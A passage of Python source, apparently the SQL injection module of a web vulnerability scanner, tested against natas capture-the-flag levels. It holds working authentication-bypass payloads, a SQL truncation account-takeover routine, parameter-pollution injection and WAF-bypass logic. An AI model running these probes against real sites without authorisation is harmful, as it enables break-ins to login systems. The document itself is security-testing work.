        均回退原 GET query 通道，避免双发。input 提取跳过 password/submit 字段，hidden 保真。"""
        if not text or "<form" not in text.lower():
            return None
        m_method = re.search(r'<form[^>]*method=["\']?(\w+)', text, re.I)
        if not m_method or m_method.group(1).lower() != "post":
            return None
        m_act = re.search(r'<form[^>]*action=["\']?([^"\' >]+)', text, re.I)
        action = m_act.group(1) if m_act else ""
        fields: Dict[str, str] = {}
        for im in re.finditer(r'<input[^>]*>', text, re.I):
            tag = im.group(0)
            nm = re.search(r'name=["\']?([^"\' >]+)', tag, re.I)
            if not nm:
                continue
            low = tag.lower()
            if 'type="password"' in low or "type='password'" in low or 'type="submit"' in low:
                continue
            name = nm.group(1)
            if 'type="hidden"' in low:
                hv = re.search(r'value=["\']?([^"\']*)', tag, re.I)
                fields[name] = hv.group(1) if hv else ""
            else:
                fields.setdefault(name, "probeuser")
        if not fields:
            return None
        return action, fields

    async def _probe_auth_bypass_login(self, url, param, parsed_query, session, normal_text) -> Optional[Dict]:
        """登录表单双判据: 基线(乱凭证)含失败文案 + 注入响应差分(失败文案消失/成功文案出现)。"""
        if not self._looks_like_login_form(normal_text):
            return None
        try:
            action, fields = self._extract_form_fields(normal_text)
        except Exception:
            return None
        if "password" not in normal_text.lower():
            return None
        # 表单里必须有 username 类字段
        user_field = None
        for k in fields:
            if k.lower() in ("username", "user", "login", "email", "uname", "name"):
                user_field = k
                break
        if user_field is None:
            return None
        from urllib.parse import urljoin
        post_url = urljoin(url, action) if action else url
        import asyncio as _aio
        try:
            base_data = dict(fields)
            base_data[user_field] = "zzwronguser9x"
            base_data["password"] = "zzwrongpw9x"
            _b = await _aio.wait_for(async_post(post_url, data=base_data, session=session, timeout=8, no_retry=True), timeout=10)
            if not (isinstance(_b, tuple) and len(_b) >= 2 and isinstance(_b[1], str)):
                return None
            base_low = _b[1].lower()
            base_fail = any(w in base_low for w in self._AUTHBYPASS_FAIL_WORDS)
            if not base_fail:
                return None  # 基线无失败文案 => 无法差分, 放弃(防误报闸)
            for payload in self._AUTHBYPASS_PAYLOADS:
                atk = dict(fields)
                atk[user_field] = payload
                atk["password"] = "zzwrongpw9x"
                _r = await _aio.wait_for(async_post(post_url, data=atk, session=session, timeout=8, no_retry=True), timeout=10)
                if not (isinstance(_r, tuple) and len(_r) >= 2 and isinstance(_r[1], str)):
                    continue
                atk_low = _r[1].lower()
                fail_gone = not any(w in atk_low for w in self._AUTHBYPASS_FAIL_WORDS)
                success_hit = any(w in atk_low for w in self._AUTHBYPASS_SUCCESS_WORDS)
                if fail_gone and success_hit:
                    return {
                        "url": post_url,
                        "parameter": user_field,
                        "payload": payload,
                        "type": "SQL注入-认证绕过(登录表单)",
                        "severity": "High",
                        "engine_confidence": "高(基线失败文案差分+成功文案双判据)",
                        "confidence": "high",
                        "evidence": "乱凭证基线含失败文案, 注入 %r 后失败文案消失且命中成功文案 (基线=%dB 注入=%dB)" % (payload, len(_b[1]), len(_r[1])),
                        "method": "auth_bypass_login",
                        "diff_ratio": 0.9,
                    }
        except Exception:
            return None
        return None

    # 族12(R16at, 2026-12-20): HPP 同键多值探针 —— natas-30 形态实证（靶侧 WIN：natas31 凭据泄露）。
    # 机制：CGI param() 列表上下文把同名参数收成列表 ⇒ $dbh->quote($val, $type) 的 $type 取到
    # 第二值（数字 1-8/12/93 = DBI SQL_* 类型常量）⇒ 数值类型跳过引号 ⇒ 第一值裸注入 SQL。
    # 命中判据（防误报）：成功文案（win/凭据回显）或响应结构截断（SQL 错误路径）——
    # 单独一项只在 POST 表单 + 字典/列表上下文后端上出现，误报面窄。
    _HPP_TYPE_CONSTS = ("2", "1", "3", "4", "5", "93", "12", "6", "7", "8")
    _HPP_INJ_PAYLOADS = ("1 or 1=1#", "1 or 1=1 --", "1' or '1'='1")
    _HPP_WIN_WORDS = ("win!", "here is your result", "the credentials for the next level",
                      "welcome", "logged in", "login successful")

    async def _probe_hpp_multi_value(self, url, param, parsed_query, session, normal_text, deadline=None) -> Optional[Dict]:
        """HPP 同键多值探针（natas30 形态）：同键双值 POST，第二值为 DBI 类型常量。

        仅对 POST 表单的 username/password 类参数触发（GET 多值形态判据噪声大，先不接）。
        双判据：①成功文案（win 族）②响应结构截断（内容区比基线缺尾部文案 = 错误路径分叉）。
        ⚠️ _extract_form_fields 会跳过 password 输入框 ⇒ 本探针必须**显式补 password 字段**
        （从 HTML 原样抓 input name，兜底 'password'），否则后端 param('password') 短路、
        全部请求拿回表单回显零差分（R16at 直跑实证，natas30 Perl 门）。
        """
        if not self._detect_post_form(normal_text):
            return None
        if param.lower() not in ("username", "user", "login", "email", "password", "passwd", "pwd"):
            return None
        try:
            action, fields = self._extract_form_fields(normal_text)
        except Exception:
            return None
        if not fields:
            return None
        # R16at: 从 HTML 原样抓 password 输入框名（_extract_form_fields 按 type="password" 跳过）。
        # 两类真实形态：显式 type="password"（natas30）与仅 name 含 pass 的裸输入框（natas14，无 type）。
        pw_field = None
        for im in re.finditer(r'<input[^>]*>', normal_text, re.I):
            tag = im.group(0)
            nm = re.search(r'name=["\']?([^"\' >]+)', tag, re.I)
            if nm and ('type="password"' in tag.lower() or "type='password'" in tag.lower()
                       or re.search(r'\bpass(word|wd)?\b', nm.group(1), re.I)):
                pw_field = nm.group(1)
                break
        if pw_field is None:
            # HTML 里确认不出 password 字段名 ⇒ 后端门(param('password'))不可满足，不发缺钥匙请求
            # （页面可见文本 "Password:" 不算证据 —— 无 name 的输入框赌名字只会白花预算，R16at 守卫实证）。
            return None
        from urllib.parse import urljoin
        post_url = urljoin(url, action) if action else url
        import asyncio as _aio
        try:
            def _base_pairs(inj: Optional[str] = None, tconst: Optional[str] = None):
                """构造请求体：list-of-tuples 保序；inj/tconst 为 None 时回单值形态。"""
                pairs = []
                for k, v in fields.items():
                    pairs.append((k, inj if (k == param and inj is not None) else v))
                    if k == param and inj is not None and tconst is not None:
                        pairs.append((param, tconst))  # 同键第二值 = DBI 类型提示
                # password 字段保真补位（后端门的第二把钥匙）
                if pw_field and pw_field != param and pw_field not in dict(pairs):
                    pairs.append((pw_field, "zzhpppw9x"))
                return pairs
            # 基线：乱凭证单值（字节级参照）
            _b = await _aio.wait_for(async_post(post_url, data=_base_pairs(), session=session, timeout=8, no_retry=True), timeout=10)
            if not (isinstance(_b, tuple) and len(_b) >= 2 and isinstance(_b[1], str)):
                return None
            base_len = len(_b[1])
            base_win = any(w in _b[1].lower() for w in self._HPP_WIN_WORDS)
            for inj in self._HPP_INJ_PAYLOADS:
                for tconst in self._HPP_TYPE_CONSTS:
                    if _budget_remaining(deadline) <= 0:
                        return None
                    _r = await _aio.wait_for(async_post(post_url, data=_base_pairs(inj, tconst), session=session, timeout=8, no_retry=True), timeout=10)
                    if not (isinstance(_r, tuple) and len(_r) >= 2 and isinstance(_r[1], str)):
                        continue
                    atk_text = _r[1]
                    atk_win = any(w in atk_text.lower() for w in self._HPP_WIN_WORDS)
                    truncated = (0 < len(atk_text) < base_len - 50)
                    if atk_win and not base_win:
                        return {
                            "url": post_url,
                            "parameter": param,
                            "payload": f"HPP({inj!r},{tconst})",
                            "type": "SQL注入-认证绕过(HPP同键多值+类型提示)",
                            "severity": "High",
                            "engine_confidence": "高(成功文案差分: 基线无win族, HPP双值命中)",
                            "confidence": "high",
                            "evidence": f"同键多值 POST（{param}={inj!r} + {param}={tconst} 类型提示）命中成功文案 (基线={base_len}B 注入={len(atk_text)}B)",
                            "method": "hpp_multi_value",
                            "diff_ratio": 0.9,
                        }
                    if truncated:
                        self.log_debug(f"[SQLi] HPP 双值响应截断（{param}={inj!r}+{tconst}）{base_len}→{len(atk_text)}B，无成功文案，不判 finding")
        except Exception:
            return None
        return None

    # 族10: SQL truncation 常量 —— 注册/登录成功词与失败词池
    _TRUNC_CREATE_WORDS = ("was created", "created!", "registered", "user added",
                           "signup successful", "registration successful", "account created")
    _TRUNC_SUCCESS_WORDS = ("welcome", "logged in", "login successful", "here is your data",
                            "your data", "the password for", "authorized", "authenticated")
    _TRUNC_FAIL_WORDS = ("wrong password", "incorrect password", "invalid password",
                         "wrong username", "incorrect username", "invalid username",
                         "user not found", "no such user", "does not exist",
                         "go away hacker", "failed", "denied")

    async def _probe_sqli_truncation(self, url, param, parsed_query, session, normal_text) -> Optional[Dict]:
        """SQL 截断认证绕过 (varchar 截断 + trim 不对称):
        ①乱凭证基线须含失败文案(校验门存在) ②注册 65B 别名行(substr 截断存储)
        ③用 64B 存储值+别名密码登录 → 成功文案 = 存储绕过证据。自闭环不依赖预置用户。"""
        if not self._looks_like_login_form(normal_text):
            return None
        try:
            action, fields = self._extract_form_fields(normal_text)
        except Exception:
            return None
        user_field = None
        for k in fields:
            if k.lower() in ("username", "user", "login", "email", "uname", "name"):
                user_field = k
                break
        if user_field is None:
            return None
        from urllib.parse import urljoin
        post_url = urljoin(url, action) if action else url
        import asyncio as _aio
        import random as _rnd
        try:
            # ①乱凭证基线 —— 必须含失败文案, 否则无校验门, 放弃(防误报闸)
            import random as _rbase
            _rnd_user = "zzw" + ("%08x" % _rbase.randrange(1 << 32))  # 随机乱用户: 一体表单下首轮必走 created/wrong, 防固定串被历史请求注册污染基线
            base_data = dict(fields)
            base_data[user_field] = _rnd_user
            base_data["password"] = "zzwrongpw9x"
            _b = await _aio.wait_for(async_post(post_url, data=base_data, session=session, timeout=8, no_retry=True), timeout=10)
            if not (isinstance(_b, tuple) and len(_b) >= 2 and isinstance(_b[1], str)):
                return None
            base_low = _b[1].lower()
            # natas27 一体表单: 乱凭证会走 createUser 分支(响应=注册成功词) —— create 词也放行
            if not (any(w in base_low for w in self._TRUNC_FAIL_WORDS)
                    or any(w in base_low for w in self._TRUNC_CREATE_WORDS)):
                return None
            # ②注册 65B 别名行: seed 14B + 填充到 65B, substr(0,64) 存 64B
            seed = "vclw" + ("%08x" % _rnd.randrange(1 << 32)) + "x"  # 14 chars, 无首尾空白
            trunc_pw = "Trunc" + ("%06x" % _rnd.randrange(1 << 24))    # 10 chars 别名密码
            pad_need = 64 - len(seed)
            long_alias = seed + " " * pad_need + "x"                   # 65B
            stored_alias = seed + " " * pad_need                       # 64B = 截断存储值
            assert len(long_alias) == 65 and len(stored_alias) == 64
            cr_data = dict(fields)
            cr_data[user_field] = long_alias
            cr_data["password"] = trunc_pw
            _c = await _aio.wait_for(async_post(post_url, data=cr_data, session=session, timeout=8, no_retry=True), timeout=10)
            if not (isinstance(_c, tuple) and len(_c) >= 2 and isinstance(_c[1], str)):
                return None
            cr_low = _c[1].lower()
            create_ok = any(w in cr_low for w in self._TRUNC_CREATE_WORDS)
            # "go away hacker"(trim guard) 或失败文案说明 create 未存储别名 → 放弃
            if "go away hacker" in cr_low:
                return None
            if not create_ok and any(w in cr_low for w in self._TRUNC_FAIL_WORDS):
                return None
            # ③用 64B 存储值 + 别名密码登录
            lg_data = dict(fields)
            lg_data[user_field] = stored_alias
            lg_data["password"] = trunc_pw
            _l = await _aio.wait_for(async_post(post_url, data=lg_data, session=session, timeout=8, no_retry=True), timeout=10)
            if not (isinstance(_l, tuple) and len(_l) >= 2 and isinstance(_l[1], str)):
                return None
            lg_low = _l[1].lower()
            fail_hit = any(w in lg_low for w in self._TRUNC_FAIL_WORDS)
            succ_hit = any(w in lg_low for w in self._TRUNC_SUCCESS_WORDS)
            if succ_hit and not fail_hit:
                return {
                    "url": post_url,
                    "parameter": user_field,
                    "payload": stored_alias,
                    "type": "SQL注入-长度截断认证绕过(SQL truncation)",
                    "severity": "High",
                    "engine_confidence": "高(65B注册截断存储+64B登录双段业务闭环)",
                    "confidence": "high",
                    "evidence": "注册 %d B 别名行(password=%s)后用 %d B 存储值登录成功 (create_ok=%s, 响应=%dB), varchar 截断+尾随空格存储绕过" % (len(long_alias), trunc_pw, len(stored_alias), create_ok, len(_l[1])),
                    "method": "sqli_truncation",
                    "diff_ratio": 0.9,
                }
        except Exception:
            return None
        return None

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        # 2026-10-20 Fix (Bundle sub-timeout drops result): Orchestration layer (phases_executor._execute_engine_check)
        # It will wrap each engine with a wait_for using engine_task_timeout_s (default 90s), timeout returns None
        # (Negative worst ~135s / Positive worst ~405s), so historically, 18 out of 25 calls ran full 90s and were cut.
        _deadline = _resolve_deadline(kwargs)

        def _budget_left() -> float:
            """剩余预算（秒）。<=0 表示已无预算，调用方必须立即收口。"""
            return _budget_remaining(_deadline)

        if _budget_left() < _BUDGET_MIN_VIABLE_S:
            self.log_debug(
                f"预算不足（剩 {_budget_left():.2f}s），直接跳过 SQLi 检测"
            )
            return None

        response_text = normal_resp[1] if isinstance(normal_resp, tuple) and len(normal_resp) > 1 else ""
        target_lower = f"{url} {param} {response_text}".lower()
        if any(item in target_lower for item in self.SQL_PARAM_BLACKLIST):
            self.log_debug(f"参数/响应包含监控特征，跳过 SQLi 检测: {param}")
            return None

        if normal_resp is None or not isinstance(normal_resp, tuple) or len(normal_resp) < 2:
            try:
                resp = await async_get(
                    url, session=session,
                    timeout=_converge_timeout(5, _budget_left()),
                    no_retry=True,
                )
                if isinstance(resp, tuple) and len(resp) >= 2:
                    normal_resp = (resp[0], resp[1] if resp[1] else "", resp[2] if len(resp) > 2 else {})
                else:
                    return None
            except Exception:  # noqa: BLE001
                return None

        _normal_status, _normal_text = normal_resp[0], normal_resp[1] if normal_resp[1] else ""

        # A线(2026-12-16): POST 表单注入位探测——主循环 payload 历史上只走 build_attack_url(GET query)，
        # 表单 POST 参数位(natas9/10/14 needle/username)永远探不到。显式 method="post" 的表单
        # 才进 POST 通道；_post_form 非 None 时主循环改用 async_post 注入 body。
        _post_form = self._detect_post_form(_normal_text)
        _post_url = urljoin(url, _post_form[0]) if _post_form and _post_form[0] else (url if _post_form else None)
        _post_fields = dict(_post_form[1]) if _post_form else None
        if _post_form:
            self.log_debug(f"[SQLi] 检测到 POST 表单注入位 action={_post_form[0] or '(self)'} fields={list(_post_fields.keys())}")

        # Fingerprint failure only degrades to "All" (larger payload set, criteria unchanged).
        db_type, db_identified = "All", False
        if _budget_left() < _BUDGET_RESERVE_S:
            self.log_debug(
                f"预算不足（剩 {_budget_left():.1f}s），跳过参数探针与数据库指纹，"
                f"直接进 payload 主循环"
            )
        else:
            # 族5: 登录表单 auth-bypass 探针——POST 表单参数在 GET query 上无特征,
            # probe_param 会误跳过, 故在门之前先试业务判据探针, 命中即收口。
            if param.lower() in ("username", "user", "login", "email"):
                _ab = await self._probe_auth_bypass_login(url, param, parsed_query, session, _normal_text)
                if _ab:
                    self.log_info("[SQLi] 登录认证绕过命中 param=" + str(param))
                    return _ab
                # 族10: SQL truncation 探针 (65B 注册截断 + 64B 登录)
                _tr = await self._probe_sqli_truncation(url, param, parsed_query, session, _normal_text)
                if _tr:
                    self.log_info("[SQLi] SQL截断认证绕过命中 param=" + str(param))
                    return _tr
                # 族12(R16at): HPP 同键多值探针（natas30 形态）—— 同键双值 + DBI 类型提示。
                _hpp = await self._probe_hpp_multi_value(url, param, parsed_query, session, _normal_text, deadline=_deadline)
                if _hpp:
                    self.log_info("[SQLi] HPP同键多值认证绕过命中 param=" + str(param))
                    return _hpp
            if not await self.probe_param(url, param, parsed_query, session):
                self.log_debug(f"参数 {param} 无响应特征，跳过")
                return None

            db_type, db_identified = await self._fingerprint_db(
                url, param, parsed_query, session, deadline=_deadline
            )
            if not db_identified:
                logger.debug(f"[{self.name}] 数据库类型未知，使用全部 Payload")
                db_type = "All"

        payloads = self._get_payloads_for_db(db_type, param, kwargs.get('max_payloads', self.max_payloads))

        if kwargs.get('enable_obfuscation', self.enable_obfuscation):
            payloads = self.obfuscate_payloads(payloads, level=1)

        # Optimization 3: Fast failure — first use a few probes to determine if full payload detection is worth it.
        # Security constraint: Probes must cover error-based + boolean-based + time-based features,
        # Any hit (response difference / SQL error / obvious delay) continues full detection to avoid missing blind spots.
        # 2026-10-21: Do not run fast failure probe gate (probes themselves do not produce conclusions,
        # just an optimization for whether to enter full payload) ⇒ directly enter the main payload loop, saving 3 probes.
        _run_fast_fail = (
            settings.sqli_fast_fail
            and len(payloads) > 5
            and _budget_left() >= _BUDGET_RESERVE_S
        )
        if _run_fast_fail:
            # Comments on defects and test data are above the function; only the call point is retained here.
            probes = select_fast_fail_probes(payloads, db_type)
            _any_signal = False
            _probe_budget_out = False
            for _probe_payload, _probe_desc in probes:
                if _budget_left() <= 0:
                    self.log_debug(f"探针阶段预算耗尽（{param}），跳出探针阶段继续主 payload 循环")
                    _probe_budget_out = True
                    break
                _is_time_probe = any(
                    k in str(_probe_payload).upper()
                    for k in ('SLEEP', 'PG_SLEEP', 'WAITFOR', 'DBMS_LOCK')
                )
                try:
                    _probe_url = build_attack_url(url, param, _probe_payload, parsed_query)
                    _probe_start = time.time()
                    _probe_resp = await async_get(
                        _probe_url,
                        session=session,
                        timeout=_converge_timeout(20 if _is_time_probe else 10, _budget_left()),
                        no_retry=True,
                    )
                    _probe_elapsed = time.time() - _probe_start
                    if not (isinstance(_probe_resp, tuple) and len(_probe_resp) >= 2):
                        continue
                    _p_status, _p_text = _probe_resp[0], _probe_resp[1] or ""
                    if _p_status in (0, 429) or _p_status >= 500:
                        # Exception 1: Contains SQL error features (error-based injection often returns DB error with 500 status code).
                        # Should be considered a hit signal; otherwise, error-based injection fails quickly during the probe phase and is never detected.
                        if self._has_sql_error(_p_text):
                            _any_signal = True
                            break
                        # Exception 2 (last link in time-based blind injection undetected): **Time probe timeout** - see docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md. Timeout is **status=0 return** n...
                        if _is_time_probe and _probe_elapsed >= 1.5:
                            _any_signal = True
                            break
                        continue
                    if self._has_sql_error(_p_text):
                        _any_signal = True
                        break
                    if _is_time_probe and _probe_elapsed >= 1.5:
                        _any_signal = True
                        break
                    # diff≈0.13), use a lower threshold to avoid misjudging quick fail signals of boolean/error-based injection.
                    # Otherwise, quick fail misjudges 'no difference' and directly returns None, full scan never executed → SQLi undetected.
                    _fast_thr = 0.1 if (len(_normal_text) < 50 or len(_p_text) < 50) else 0.15
                    _has_diff, _diff = self.has_response_diff(
                        normal_resp,
                        (_p_status, self.strip_payload_reflection(_p_text, _probe_payload), {}),
                        threshold=_fast_thr,
                    )
                    if _has_diff:
                        _any_signal = True
                        break
                except Exception:  # noqa: BLE001
                    continue

            # Criteria remain unchanged on the premise that 'the probe has indeed run and all are without difference' ⇒ Continue main payload loop when budget is interrupted.
            if not _any_signal and not _probe_budget_out:
                self.log_debug(
                    f"参数 {param} 快失败：{len(probes)} 个探针（含布尔/时间盲注）"
                    f"均无差异，跳过 SQLi 全量检测（{len(payloads)} payloads）"
                )
                return None

        compliant = kwargs.get('compliant', False)

        _confirmed: Optional[Dict] = None
        # Many targets (ASP.NET custom error pages, etc.) return **common error pages** (no SQL error) with 500 status code.
        # If the table scan is completed without confirming any finding, downgrade to report 'suspicious error-based injection (error page shape is the same).
        _quote_500_evidence: Optional[Dict] = None

        _waf_tracker = WafBlockTracker(family_bail=_WAF_BLOCK_BAIL)
        _payload_families = [classify_payload_family(_p) for _p, _ in payloads]

        for _idx, (payload, desc) in enumerate(payloads):
            _fam = _payload_families[_idx]
            if _waf_tracker.exhausted(_fam):
                continue
            # Payload is prefixed, and boolean/error-based are naturally ranked before time-based blind injection ⇒ Break when budget is exhausted.
            if _budget_left() <= 0:
                self.log_debug(f"主 payload 循环预算耗尽（{param}），提前收口并返回已确认结果")
                break
            if compliant:
                await asyncio.sleep(1.0 / max(1, settings.rps))

            is_time_based = any(kw in payload.upper() for kw in ['SLEEP', 'PG_SLEEP', 'WAITFOR', 'DBMS_LOCK'])
            # 2026-10-21: Request timeout converges to remaining budget (core fix).
            _base_timeout = 20 if is_time_based else settings.timeout
            timeout = _converge_timeout(_base_timeout, _budget_left())
            # If timeout is due to **budget truncation** (timeout < base), it's not 'target is SLEEP hung'.
            # Need to sleep for 5s, 12s timeout still indicates it's hung ⇒ Retain original judgment.
            _timeout_truncated = timeout < (_base_timeout / 2.0)

            # A线(2026-12-16): 双通道发送——POST 表单位用 async_post 注入 body(其余字段保真)，
            # 其余维持原 GET query 通道。判分逻辑(报错/差分/时间盲注/WAF tracker)零改动。
            if _post_form and _post_url and _post_fields is not None:
                attack_url = _post_url
                _post_data = dict(_post_fields)
                _post_data[param] = payload
            else:
                attack_url = build_attack_url(url, param, payload, parsed_query)
                _post_data = None

            try:
                start_time = time.time()
                # 5xx indicates an error-based SQL injection signal, not an instantaneous failure; no_retry previously only affected time-based retries ⇒ each error payload is retried 3 times, full SQLi detection accumulates 113s, and after being killed by wait_for(120) in the orchestration layer, it silently returns None. Therefore, injection requests should not be retried (the other half is fixed in `core/scanner.py`'s safe_request).
                if _post_data is not None:
                    resp = await async_post(attack_url, data=_post_data, session=session, timeout=timeout, no_retry=True)
                else:
                    resp = await async_get(attack_url, session=session, timeout=timeout, no_retry=True)
                elapsed = time.time() - start_time

                if isinstance(resp, tuple) and len(resp) >= 2:
                    attack_status, attack_text = resp[0], resp[1] if resp[1] else ""
                else:
                    attack_status = 0
                    attack_text = ""

                # async_get timeouts return status=0 instead of throwing exceptions ⇒ the original `except asyncio.TimeoutError` is never reached; 'skip if status code is 0' is only allowed when the response contains SQL error features ⇒ the strongest signal of time-based blind injection (requests hung by SLEEP) is discarded as 'response instability' ⇒ silent leak when the target hangs. Therefore, explicit determination must be made before skipping.
                if is_timeout_result(resp):
                    if is_time_based and not _timeout_truncated:
                        _confirmed = {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'SQL注入-时间盲注({desc})',
                            'severity': 'High',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': f'请求超时 ({timeout}s)，可能触发 SLEEP',
                            'diff_ratio': 0.5,
                            'time_based': True,
                            'timeout': True,
                            'db_type': db_type,
                            'method': 'time_based'
                        }
                        break
                    if is_time_based and _timeout_truncated:
                        # The timeout is caused by us cutting it short within the budget (it was supposed to sleep for 5s, but it was cut to <5s).
                        self.log_debug(
                            f"请求超时但超时被预算截断（{timeout}s < {_base_timeout}s），"
                            f"按预算截断处理，不判时间盲注"
                        )
                    self.log_debug(f"请求超时: {attack_url}")

                # Accuracy fix: server errors/throttling/connection failures (5xx/429/0) are unrelated to the payload.
                # Exception: response already contains SQL error features (error-based injection often returns 500 for DB errors).
                # It cannot be skipped as unstable, and it must fall into the following error-based injection judgment (otherwise, error-based injection will always be missed).
                if attack_status in (0, 429) or attack_status >= 500:
                    if self._has_sql_error(attack_text):
                        pass  # If it contains SQL error features, continue with the following error-based injection judgment.
                    else:
                        self.log_debug(f"攻击响应不稳定 (状态码 {attack_status})，跳过 payload: {payload[:30]}")
                        # While attack payloads (quote/time family, etc.) trigger 5xx and have no SQL error features,
                        if _quote_500_evidence is None and normal_resp[0] == 200 and attack_status >= 500:
                            _quote_500_evidence = {
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'type': 'SQL注入-疑似报错注入(错误页同形)',
                                'severity': 'Low',
                                'confidence': 'low',
                                'engine_confidence': '低',
                                'evidence': (
                                    f'payload {payload!r} 触发 HTTP {attack_status}（基线 200）。'
                                    f'响应为通用错误页（无 SQL 报错特征，错误细节被吞）；'
                                    f'同参数后续 5xx 达 {_UNSTABLE_BAIL} 次阈值时带此证据退出。'
                                ),
                                'needs_manual': True,
                                'method': 'error_probe_shape',
                                'db_type': db_type,
                            }
                        # P1-15b: Target is continuously unreachable/throttled (including countermeasures and bans judged as status 0).
                        if self._note_unstable_block(url, param) >= _UNSTABLE_BAIL:
                            self.log_debug("目标持续不稳定，停止该参数后续 SQLi 检测")
                            break
                        continue

                if attack_status in (403, 406) and len(attack_text) < 100:
                    self.log_debug(f"检测到 WAF 阻断 (状态码 {attack_status})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        "unknown", normal_resp
                    )
                    if bypass_result:
                        _confirmed = bypass_result
                        break
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                # R16r(2026-12-16): 与 CMDI 同源缺陷 —— 正文侧 WAF 签名是弱证据，
                # 弱证据分支 continue 会吞掉已到手的强证据（SQL 报错特征）。此处把报错特征判据
                # 前置于 WAF 启发式，保持两层防误报（基线已有 / payload 回显 均排除）。
                matched_phrases = self._matched_sql_error_phrases(attack_text)
                if matched_phrases:
                    # Baseline comparison (aligned with UNION path): If the error phrase already exists in the normal response
                    # It is not considered an injection trigger → skip, to avoid misjudging static content like the target home page as error-based injection.
                    _norm_lower = (_normal_text or '').lower()
                    _payload_lower = payload.lower()
                    new_phrases = [
                        p for p in matched_phrases
                        if p not in _norm_lower and p not in _payload_lower
                    ]
                    if new_phrases:
                        evidence = self._extract_sql_error(attack_text)
                        _confirmed = {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'SQL注入-报错注入({desc})',
                            'severity': 'High',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': f'SQL错误特征(新出现): {evidence}',
                            'diff_ratio': 0.5,
                            'elapsed': elapsed,
                            'db_type': db_type,
                            'method': 'error_based',
                            'sql_error_phrases': new_phrases
                        }
                        break
                    self.log_debug(
                        f"参数 {param} 响应含 SQL 报错关键词但基线已存在，"
                        f"判定为静态噪声，跳过报错注入"
                    )
                    continue

                waf_type = await self.detect_waf(attack_text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        _confirmed = bypass_result
                        break
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                if is_time_based and elapsed >= 2.0:
                    reverse_payload = self._generate_reverse_payload(payload)
                    if reverse_payload and 'sleep' in reverse_payload.lower():
                        _synth = re.sub(r'SLEEP\(\d+\)', '1=1', reverse_payload, flags=re.I)
                        if _synth != reverse_payload:
                            reverse_payload = _synth
                    if reverse_payload and reverse_payload != payload:
                        is_real_time_based, diff = await self._verify_time_based(
                            url, param, payload, reverse_payload, parsed_query, session,
                            deadline=_deadline,
                        )
                        if is_real_time_based:
                            _confirmed = {
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'type': f'SQL注入-时间盲注({desc})',
                                'severity': 'High',
                                'engine_confidence': '高',
                                'confidence': 'high',
                                'evidence': f'确认延迟 {diff:.1f}s (对比请求正常)；'
                                            f'[差分锚点] matched_param={param}; diff_text=差分链条：延时差分（载荷 {diff:.1f}s vs 无延时对照）与对照差分复测复核构成证据链',
                                'matched_param': param,
                                'diff_text': f'延时差分：载荷请求 {diff:.1f}s 超出无延时对照 3.0s 阈值（复测复核通过）',
                                'diff_ratio': 0.5,
                                'time_based': True,
                                'elapsed': elapsed,
                                'db_type': db_type,
                                'method': 'time_based'
                            }
                            break
                    elif elapsed > 8.0:
                        # note archived during the English-only comment cleanup; the original Chinese text is kept in the cleanup change log
                        self.log_debug(
                            f"参数 {param} 单次响应延迟 {elapsed:.1f}s 但无 A/B 延时复核，"
                            f"按⑧策略跳过疑似时间盲注"
                        )
                        continue

                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (attack_status, self.strip_payload_reflection(attack_text, payload), {}),
                    threshold=0.15
                )

                if has_diff:
                    reverse_payload = self._generate_reverse_payload(payload)
                    if reverse_payload and reverse_payload != payload:
                        # ab_verify uses safe_request (timeout fixed settings.timeout, outside the module)⇒
                        if _budget_left() < _BUDGET_RESERVE_S:
                            self.log_debug(
                                f"预算不足（剩 {_budget_left():.1f}s），跳过 A/B 复核并收口"
                            )
                            break
                        try:
                            # 2026-10-21: ab_verify internally uses safe_request (timeout fixed settings.timeout),
                            ab_result = await asyncio.wait_for(
                                self.ab_verify(
                                    url, param, payload, reverse_payload,
                                    parsed_query, session, normal_resp
                                ),
                                timeout=max(1.0, _budget_left()),
                            )
                        except Exception:  # noqa: BLE001 # 2026-10-26: Original full-width bracket notation is illegal, ruff warning but not effective (health report P1)
                            self.log_debug("A/B 复核未在预算内完成，按未验证处理")
                            ab_result = {'verified': False, 'diff_ratio': 0.0}
                        if not ab_result.get('verified', False):
                            try:
                                _rev_url = build_attack_url(url, param, reverse_payload, parsed_query)
                                _rr = await async_get(_rev_url, session=session, timeout=timeout, no_retry=True)
                                if (isinstance(_rr, tuple) and len(_rr) >= 2
                                        and _rr[0] not in (0, 429) and _rr[0] < 500
                                        and self._digits_only_diff(
                                            self.strip_payload_reflection(attack_text, payload),
                                            self.strip_payload_reflection(_rr[1] or "", reverse_payload),
                                        )):
                                    ab_result = {'verified': True, 'diff_ratio': 0.3,
                                                 'evidence': 'A/B 仅数字令牌差异'}
                                    self.log_debug(
                                        f"参数 {param} A/B 数字骨架一致且数字令牌不同，"
                                        f"判定无特征布尔差异成立"
                                    )
                            except Exception:  # noqa: BLE001
                                logger.debug("suppressed exception (engine audit)")
                        if ab_result.get('verified', False):
                            # 2026-11-08 fix (missing the first cause of the parameter family report): Benign comparison must be**valid itself**.
